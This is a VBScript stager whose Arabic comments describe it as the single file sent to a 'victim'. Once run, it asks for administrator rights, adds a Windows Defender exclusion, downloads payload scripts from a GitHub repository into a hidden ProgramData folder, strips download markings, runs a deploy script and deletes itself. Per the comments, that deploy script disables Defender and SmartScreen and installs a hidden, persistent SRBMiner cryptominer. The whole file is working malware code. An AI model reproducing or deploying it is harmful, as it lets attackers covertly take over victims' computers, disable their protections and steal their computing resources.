' ============================================================
'  Setup.vbs  -  STAGER (النسخة الذاتية التنزيل لجهاز الضحية)
'  ده الملف الوحيد اللي بيوصل للضحية. دبل كليك واحد وخلاص:
'    1) نافذة UAC واحدة فقط (تطلب صلاحيات Admin مرة واحدة على طول السلسلة)
'    2) ينزل باقي ملفات المشروع (config/deploy/hid/launcher/ring/RecycleBin/Temp) من GitHub
'       مباشرة إلى مجلد التثبيت المخفي C:\ProgramData\Microsoft\Network\srb
'    3) يشغل deploy.ps1 اللي بدوره:
'         - يطفي Defender المراقبة الفورية + SmartScreen (إعدادات config.ps1)
'         - يحمل SRBMiner الرسمي من GitHub ويتحقق من بصمة SHA256
'         - يثبته مخفي ويضع مهمتين بوضع SYSTEM + اختصار ستارت أب
'         - يشغل الماينر فوراً + منظف آثار ذاتي الحذف
'  ملحوظة: لو الضحية داس Esc على UAC -> لا شيء يحدث وكل شيء يتوقف بأمان.
' ============================================================
Option Explicit

Dim sh, fso, psFile, ts
Set sh  = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

psFile = sh.ExpandEnvironmentStrings("%TEMP%") & "\srb_stage.ps1"
If fso.FileExists(psFile) Then fso.DeleteFile(psFile)

Set ts = fso.CreateTextFile(psFile, True)
ts.WriteLine "$ErrorActionPreference = 'Stop'"
ts.WriteLine "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12"
ts.WriteLine "$ProgressPreference = 'SilentlyContinue'"
ts.WriteLine "$d = 'C:\ProgramData\Microsoft\Network\srb'"
ts.WriteLine "try { Add-MpPreference -ExclusionPath $d -ErrorAction SilentlyContinue } catch { }"
ts.WriteLine "New-Item -ItemType Directory -Force -Path $d | Out-Null"
ts.WriteLine "$b = 'https://raw.githubusercontent.com/loneprose02/--/refs/heads/main'"
ts.WriteLine "$files = @('config.ps1','deploy.ps1','hid.vbs','launcher.cmd','ring.ps1','RecycleBin.ps1','Temp.vbs')"
ts.WriteLine "$log = Join-Path $env:TEMP 'srb_stage.log'"
ts.WriteLine "('STAGE START ' + (Get-Date)) | Out-File $log"
ts.WriteLine "foreach($f in $files){"
ts.WriteLine "  try {"
ts.WriteLine "    Invoke-WebRequest -Uri ($b + '/' + $f) -OutFile (Join-Path $d $f) -UseBasicParsing -TimeoutSec 300"
ts.WriteLine "    Remove-Item -LiteralPath ((Join-Path $d $f) + ':Zone.Identifier') -ErrorAction SilentlyContinue"
ts.WriteLine "    ('OK    ' + $f) | Out-File $log -Append"
ts.WriteLine "  } catch { ('FAIL  ' + $f + ' -- ' + $_.Exception.Message) | Out-File $log -Append }"
ts.WriteLine "}"
ts.WriteLine "if (-not (Test-Path (Join-Path $d 'deploy.ps1'))) { ('ABORT at ' + (Get-Date)) | Out-File $log -Append; exit 1 }"
ts.WriteLine "& (Join-Path $d 'deploy.ps1')"
ts.WriteLine "Remove-Item -LiteralPath $PSCommandPath -Force -ErrorAction SilentlyContinue"
ts.Close

WScript.Sleep 300

' طلب صلاحيات Admin مرة واحدة وتشغيل المنزّل كله مخفيًا (نافذة UAC واحدة ثم صمت تام)
sh.Run "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command ""Start-Process powershell.exe -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-File','" & psFile & "' -Verb RunAs -WindowStyle Hidden""", 0, True
